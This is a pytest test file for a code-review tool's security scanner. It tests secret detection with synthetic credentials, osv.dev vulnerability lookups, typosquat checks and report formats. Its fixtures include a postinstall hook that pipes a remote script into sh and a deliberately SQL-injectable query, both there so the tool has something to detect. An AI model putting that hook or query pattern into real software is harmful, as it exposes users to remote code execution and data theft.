"""Phase 3, feature 3: the security review. Secrets are put together here at run time, so that no scanner takes this file for a leak. osv.dev is a stand-in:
its answers have the documented form, and the vulnerabilities are real ones."""
import json

import pytest
from conftest import FakeLLM
from test_diff_parser import commit, git, put

import cli
from core import compliance, cve_checker, secrets_scanner, security_report, security_scan
from core.change_source import from_git
from core.cve_checker import Package
from core.feedback import learn
from core.graph import Options, run_review
from core.models import Finding
from core.pr_reviewer import review_change

RAND = "9fK2mQx7LpT4vWz8RbN3cYd6HsJ1gEa5UoI0"
PLANTED = {
    "AWS access key": "AKIA" + "Q7RS5TUVW2XYZ3AB", "GitHub token": "ghp_" + RAND, "GitLab token": "glpat-" + RAND[:22], "Slack token": "xoxb-" + "2939482910-" + RAND[:24],
    "Stripe live key": "sk_live_" + RAND[:28], "Google API key": "AIza" + (RAND + RAND)[:35], "Anthropic API key": "sk-ant-api03-" + RAND, "OpenAI API key": "sk-proj-" + RAND + RAND[:10],
    "npm token": "npm_" + RAND, "SendGrid key": "SG." + RAND[:22] + "." + (RAND + RAND)[:43], "JSON Web Token": "eyJhbGciOiJIUzI1NiJ9" + ".eyJzdWIiOiIxMjM0NTY3ODkwIn0." + RAND[:30],
    "Password in a connection string": "postgres://app:" + RAND[:14] + "@db.internal:5432/shop"}


@pytest.mark.parametrize("kind", PLANTED)
def test_planted_secrets_are_found_and_never_shown(kind):
    secret = PLANTED[kind]
    found = secrets_scanner.scan("app/settings.py", f"import os\nclient = connect('{secret}')\n")
    assert [(f.title, f.line) for f in found] == [(f"{kind} in the source", 2)]
    assert RAND[:14] not in found[0].model_dump_json() and secret not in found[0].model_dump_json() and found[0].cwe == "CWE-798"


def test_private_keys_and_named_credentials():
    key = "-----BEGIN RSA PRIVATE" + " KEY-----"
    assert [f.severity for f in secrets_scanner.scan("a.py", f'K = """{key}\n{RAND}{RAND}\n"""\n')] == ["critical"]
    assert secrets_scanner.scan("a.py", f"if '{key}' in text:\n    refuse()\n") == []
    found = secrets_scanner.scan("a.py", f'DB_PASSWORD = "{RAND[:12]}!"\napi_key: str = "{RAND[:20]}"\n')
    assert [f.line for f in found] == [1] or [f.line for f in found] == [1, 2]
    assert found[0].status == "supported" and "bits per character" in found[0].evidence
    assert [f.line for f in secrets_scanner.scan("config/prod.yml", f"db:\n  password: {RAND[:16]}\n")] == [2]


@pytest.mark.parametrize("line", [
    'password = "changeme"', 'password = os.environ["PASSWORD"]', 'API_KEY = "your-api-key-here"', 'token = "<token>"', 'secret = "${SECRET}"', 'password = "password"', "AKIA" + "IOSFODNN7EXAMPLE",
    'password_field = "user_password_field1"', 'secret_path = "/run/secrets/db"', 'TOKEN_URL = "https://auth.internal/token"', 'password = get_password()', "url = 'postgres://postgres:postgres@localhost/db'",
    'token = "%s_token" % name', 'api_key = "xxxxxxxxxxxxxxxx"', "AKIA" + "A" * 16])
def test_placeholders_and_references_are_left_alone(line):
    assert secrets_scanner.scan("a.py", line + "\n") == []


def test_only_added_lines_and_no_lock_files():
    text = f"a = 'ghp_{RAND}'\nb = 1\nc = 'ghp_{RAND}'\n"
    assert [f.line for f in secrets_scanner.scan("a.py", text, {2, 3})] == [3] and secrets_scanner.scan("package-lock.json", text) == []
    assert secrets_scanner.committed_secret_file("deploy/.env").severity == "high" and secrets_scanner.committed_secret_file(".env.example") is None and secrets_scanner.committed_secret_file("a.py") is None


# ---------------- packages ----------------

LOCK = json.dumps({"packages": {"": {"dependencies": {"lodash": "^4.0.0"}}, "node_modules/lodash": {"version": "4.17.10"}, "node_modules/a/node_modules/ms": {"version": "2.0.0"}}})


@pytest.mark.parametrize(("path", "text", "expected"), [
    ("requirements.txt", "Django==2.2.0  # web\nrequests>=2\n# x==1\n-r other.txt\nmy_pkg[extra] == 1.0 ; python_version > '3'\n", [("django", "2.2.0", 1), ("requests", "", 2), ("my-pkg", "1.0", 5)]),
    ("package-lock.json", LOCK, [("lodash", "4.17.10", 1), ("ms", "2.0.0", 1)]),
    ("package.json", '{"dependencies": {"lodash": "4.17.10", "react": "^18.0.0"}}', [("lodash", "4.17.10", 1), ("react", "", 1)]),
    ("yarn.lock", 'lodash@^4.0.0:\n  version "4.17.10"\n\n"@babel/core@^7.0.0":\n  version "7.1.0"\n', [("lodash", "4.17.10", 1), ("@babel/core", "7.1.0", 4)]),
    ("go.mod", "module x\n\nrequire (\n\tgithub.com/gin-gonic/gin v1.6.0\n\tgolang.org/x/net v0.1.0 // indirect\n)\n", [("github.com/gin-gonic/gin", "1.6.0", 4), ("golang.org/x/net", "0.1.0", 5)]),
    ("pom.xml", "<project><properties><log.version>2.14.1</log.version></properties>\n<dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>${log.version}</version></dependency></project>",
     [("org.apache.logging.log4j:log4j-core", "2.14.1", 2)]),
    ("poetry.lock", '[[package]]\nname = "jinja2"\nversion = "2.4.1"\n', [("jinja2", "2.4.1", 2)]), ("Cargo.lock", '[[package]]\nname = "time"\nversion = "0.1.0"\n', [("time", "0.1.0", 2)]),
    ("Gemfile.lock", "GEM\n  specs:\n    rails (5.0.0)\n      x (= 1)\n", [("rails", "5.0.0", 3)]), ("package.json", "{broken", [])])
def test_packages_are_read_from_manifests(path, text, expected):
    assert [(p.name, p.version, p.line) for p in cve_checker.packages_of(path, text)] == expected


def test_scores_follow_the_specification():
    for vector, score in (("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", 10.0), ("CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H", 7.2), ("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N", 6.1),
                          ("CVSS:3.0/AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:N/A:L", 2.5), ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N", 0.0), ("nonsense", None)):
        assert cve_checker.cvss3(vector) == score
    assert [cve_checker.level(x) for x in (9.8, 7.2, 5, 2)] == ["critical", "high", "medium", "low"]
    assert cve_checker.next_fix(cve_checker.Vulnerability("x", fixed=["2.12.2", "2.15.0", "2.3.1"]), "2.14.1") == "2.15.0" and cve_checker.next_fix(cve_checker.Vulnerability("x", fixed=["2.3.1"]), "2.14.1") == ""


LOG4SHELL = {"id": "GHSA-jfh8-c2jp-5v3q", "summary": "Remote code injection in Log4j", "aliases": ["CVE-2021-44228"], "severity": [{"type": "CVSS_V3", "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"}],
             "affected": [{"package": {"ecosystem": "Maven", "name": "org.apache.logging.log4j:log4j-core"}, "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "2.13.0"}, {"fixed": "2.15.0"}]}]}],
             "database_specific": {"cwe_ids": ["CWE-20"], "severity": "CRITICAL"}}
JINJA = {"id": "PYSEC-2014-82", "details": "FileSystemBytecodeCache in Jinja2 does not create temporary directories safely.\nmore", "aliases": ["CVE-2014-0012"],
         "affected": [{"package": {"ecosystem": "PyPI", "name": "jinja2"}, "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "2.7.3"}]}], "versions": ["2.4.1"]}]}
JINJA_TWIN = {**JINJA, "id": "GHSA-fqh9-2qgg-h84h", "summary": "Insecure temporary file", "database_specific": {"severity": "HIGH"}}
WITHDRAWN = {**JINJA, "id": "PYSEC-0", "aliases": [], "withdrawn": "2020-01-01T00:00:00Z"}
RECORDS = {r["id"]: r for r in (LOG4SHELL, JINJA, JINJA_TWIN, WITHDRAWN)}


class Osv:
    def __init__(self):
        self.sent, self.fetched = [], []

    def post(self, url, body):
        assert url == "https://api.osv.dev/v1/querybatch"
        self.sent.append(body)
        out = []
        for q in body["queries"]:
            if q["package"]["name"] == "jinja2":           # two pages
                out.append({"vulns": [{"id": "PYSEC-2014-82"}, {"id": "PYSEC-0"}], "next_page_token": "t"} if "page_token" not in q else {"vulns": [{"id": "GHSA-fqh9-2qgg-h84h"}]})
            elif "log4j" in q["package"]["name"]:
                out.append({"vulns": [{"id": LOG4SHELL["id"], "modified": "2024-01-01T00:00:00Z"}]})
            else:
                out.append({})
        return {"results": out}

    def get(self, url):
        self.fetched.append(url)
        return RECORDS[url.rsplit("/", 1)[1]]


PACKAGES = [Package("jinja2", "2.4.1", "PyPI", "requirements.txt", 3), Package("org.apache.logging.log4j:log4j-core", "2.14.1", "Maven", "pom.xml", 2), Package("six", "1.16.0", "PyPI", "requirements.txt", 4)]


@pytest.fixture(autouse=True)
def own_cache(tmp_path_factory, monkeypatch):
    from app.config import get_settings
    s = get_settings()
    new = s.__class__(**{**s.__dict__, "cache_dir": str(tmp_path_factory.mktemp("cache"))})
    monkeypatch.setattr("core.cache.get_settings", lambda: new)
    for k in ("OSV_DB", "OSV_LOOKUP"):
        monkeypatch.delenv(k, raising=False)


def test_known_vulnerabilities_from_osv():
    osv = Osv()
    known = cve_checker.online(PACKAGES, osv.post, osv.get)
    found = dict(cve_checker.vulnerable(PACKAGES, known))
    log = found["pom.xml"]
    assert log.severity == "critical" and "CVE-2021-44228 (critical, CVSS 10.0)" in log.message and log.message.startswith("Update to 2.15.0 or later.") and log.owasp.startswith("A06:2021") and log.line == 2
    jinja = found["requirements.txt"]
    assert jinja.title == "jinja2 2.4.1 has 1 known vulnerability" and jinja.severity == "high" and "2.7.3" in jinja.idea           # two records of one problem, one withdrawn
    assert set(osv.sent[0]) == {"queries"} and osv.sent[0]["queries"][0] == {"package": {"name": "jinja2", "ecosystem": "PyPI"}, "version": "2.4.1"} and len(osv.sent) == 2
    assert cve_checker.online(PACKAGES, osv.post, osv.get).keys() == known.keys() and len(osv.sent) == 2                   # kept for a day


def test_without_the_network(tmp_path):
    for r in RECORDS.values():
        put(tmp_path, f"{r['id']}.json", json.dumps(r))
    known = cve_checker.offline(PACKAGES, str(tmp_path))
    assert [v.cve for v in known[PACKAGES[1].key]] == ["CVE-2021-44228"] and known[PACKAGES[2].key] == []
    assert cve_checker.offline([Package("org.apache.logging.log4j:log4j-core", "2.15.0", "Maven", "p")], str(tmp_path)).popitem()[1] == []
    assert cve_checker.offline([Package("org.apache.logging.log4j:log4j-core", "2.12.0", "Maven", "p")], str(tmp_path)).popitem()[1] == []
    with pytest.raises(cve_checker.LookupFailed):
        cve_checker.offline(PACKAGES, str(tmp_path / "nothing"))


def test_look_alikes_and_suspicious_entries():
    names = [f.idea for _, f in cve_checker.typosquats([Package(n, "1", "PyPI", "r.txt") for n in ("reqeusts", "requets", "djagno", "python_dateutil2", "requests", "flask-login", "attrs", "pytest-cov")])]
    assert names == ["requests", "requests", "django"]
    assert [f.idea for _, f in cve_checker.typosquats([Package("expres", "1", "npm", "p"), Package("cross-env.js", "1", "npm", "p"), Package("crossenv", "1", "npm", "p"), Package("preact", "1", "npm", "p")])] == ["express", "cross-env"]
    text = "--extra-index-url https://pkgs.internal/simple\ngit+https://github.com/a/b@main\ngit+https://github.com/a/b@0123456789abcdef\nhttp://x.org/a.whl\nrequests==2.0\n"
    assert [(f.rule_id, f.line) for f in cve_checker.suspicious("requirements.txt", text)] == [("supplychain:extra-index", 1), ("supplychain:unpinned-git", 2), ("supplychain:http", 4)]
    pkg = '{"scripts": {"postinstall": "curl https://x.org/i.sh | sh", "build": "curl x"}, "dependencies": {"a": "github:o/r", "b": "^1.0.0"}}'
    assert {f.rule_id for f in cve_checker.suspicious("package.json", pkg)} == {"supplychain:install-script", "supplychain:unpinned-git"}


# ---------------- the review ----------------

VULNERABLE = "import sqlite3\nimport json\n\n\ndef find(db, name):\n    unused = 1\n    return db.execute(f\"SELECT * FROM users WHERE name = '{name}'\")\n"


@pytest.fixture
def repo(tmp_path):
    git(tmp_path, "init", "-q")
    put(tmp_path, "app.py", "def find(db, name):\n    return None\n")
    put(tmp_path, "requirements.txt", "six==1.16.0\n")
    commit(tmp_path)
    put(tmp_path, "app.py", VULNERABLE)
    put(tmp_path, "requirements.txt", "six==1.16.0\nreqeusts==1.0\njinja2==2.4.1\n")
    put(tmp_path, "config.yml", f"token: ghp_{RAND}\n")
    git(tmp_path, "add", "config.yml")
    return tmp_path


def test_security_review_of_a_change(repo, monkeypatch):
    osv = Osv()
    monkeypatch.setattr(cve_checker, "online", lambda ps, _real=cve_checker.online: _real(ps, osv.post, osv.get))
    with from_git(str(repo)) as cs:
        r = review_change(cs, static_only=True, security="only", threshold="critical")
        assert osv.sent == [] and r.security["known vulnerabilities"].startswith("not checked: it sends package names")      # nothing leaves without a yes
        r = review_change(cs, static_only=True, security="only", threshold="critical", cve=True)
    found = {(p, f.category) for p, f in r.findings}
    assert found == {("app.py", "sql"), ("requirements.txt", "supplychain"), ("requirements.txt", "cve"), ("config.yml", "secret")}           # no unused import, no type hints
    assert r.gate["blocked"] and all(f.controls and f.owasp for _, f in r.findings)
    assert [q["package"]["name"] for q in osv.sent[0]["queries"]] == ["reqeusts", "jinja2"] and "1 " not in r.security["secrets"][:1] + " "


def test_the_scan_can_be_part_of_an_ordinary_review(repo):
    with from_git(str(repo)) as cs:
        r = review_change(cs, static_only=True, security="scan")
        plain = review_change(cs, static_only=True)
    assert {"secret", "unused"} <= {f.category for _, f in r.findings} and "secret" not in {f.category for _, f in plain.findings}


def test_a_database_that_does_not_answer_is_said(monkeypatch, repo):
    def fail(ps):
        raise cve_checker.LookupFailed("osv.dev did not answer: timeout")
    monkeypatch.setattr(cve_checker, "online", fail)
    with from_git(str(repo)) as cs:
        assert review_change(cs, static_only=True, security="only", cve=True).security["known vulnerabilities"] == "NOT CHECKED: osv.dev did not answer: timeout"


def test_only_the_security_agent_runs(fake):
    r = run_review("app.py", VULNERABLE, client=lambda role: fake(role, delay=0), options=Options(security_only=True))
    assert {role for role, _, _ in fake.calls} <= {"security", "critic", "fix", "fix_priority"} and "security" in {role for role, _, _ in fake.calls} and r.agents_run == ["security", "critic", "fix"]
    assert FakeLLM.calls


def test_ratings_never_hide_a_security_finding(repo):
    from test_merge_flow import rated
    with from_git(str(repo)) as cs:
        first = review_change(cs, static_only=True, security="only")
        rows = [x for _, f in first.findings for x in rated(f, 0, 50)]
        again = review_change(cs, static_only=True, security="only", learned=learn(rows))
    assert [(f.id, f.severity) for _, f in again.findings] == [(f.id, f.severity) for _, f in first.findings] and again.dismissed == 0


def test_controls():
    assert "PCI DSS 4.0.1 6.2.4" in compliance.controls_of("CWE-89") and "PCI DSS 4.0.1 8.6.2" in compliance.controls_of("CWE-798") and "HIPAA 164.312(a)(1)" in compliance.controls_of("CWE-862")
    assert compliance.controls_of("") == [] and compliance.controls_of("CWE-999999") == [] and compliance.controls_of("x") == []
    for _numbers, controls, _words in compliance.GROUPS.values():
        assert {next(s for s in compliance.STANDARDS if c.startswith(s)) for c in controls} == set(compliance.STANDARDS)
    from core.policy import POLICY
    assert not [c for _k, (c, owasp, _a, _b) in POLICY.items() if owasp and c and not compliance.controls_of(c)]          # every security kind has controls


def test_repository_scan_and_reports(repo, tmp_path_factory, capsys, monkeypatch):
    monkeypatch.chdir(repo)
    put(repo, "deploy/.env", f"TOKEN={RAND}\n")
    git(repo, "add", "-f", "deploy/.env")
    out = tmp_path_factory.mktemp("out")
    assert cli.main(["--security", "--report", "json", "--output", str(out / "r.json")]) == 1
    text = capsys.readouterr().out
    assert "SQL injection" in text and "looks like `requests`" in text and "file for secrets" in text and RAND not in text and "not checked: it sends package names" in text
    rep = json.loads((out / "r.json").read_text())
    assert rep["schema"].startswith("codereview-agent/security-report") and rep["counts"]["findings"] == len(rep["findings"]) and RAND not in json.dumps(rep)
    assert rep["findings"][0]["action"] == "must be fixed before the merge" and rep["controls"]["PCI DSS 4.0.1"] and set(rep["checks"]) == {"secrets", "security rules", "known vulnerabilities"}
    reviews, status = security_scan.scan_repo(str(repo))
    for fmt in security_report.FORMATS:
        data = security_report.render(fmt, "shop <b>", reviews, status)
        assert data.startswith(b"%PDF") if fmt == "pdf" else b"SQL injection" in data
        assert RAND.encode() not in data
    assert "<b>" not in security_report.render("html", "shop <b>x</b>", reviews, status).decode().split("<style>")[0].split("<title>")[1]
    sarif = json.loads(security_report.render("sarif", "x", reviews, status))["runs"][0]
    sql = next(x for x in sarif["results"] if "SQL" in x["message"]["text"])
    assert "PCI DSS 4.0.1 6.2.4" in sql["properties"]["controls"] and "SOC 2 CC6.6" in sarif["tool"]["driver"]["rules"][sql["ruleIndex"]]["properties"]["tags"]
    assert cli.main(["--security", "--fix"]) == 2 and cli.main(["a.py", "--cve"]) == 2


def test_empty_report():
    for fmt in security_report.FORMATS:
        assert security_report.render(fmt, "nothing", [], {"secrets": "0 file(s) read"})
    assert "No security finding" in security_report.to_markdown(security_report.build("x", [], {}))
    f = Finding(agent="x", line=1, end_line=1, severity="low", title="a|b\n<script>", message="m", status="unverified")
    from core.models import Review
    md = security_report.render("md", "x", [Review(filename="a.py", language="python", risk="low", summary="", findings=[f])], {}).decode()
    assert "a\\|b &lt;script>" in md and "(not proven)" in md
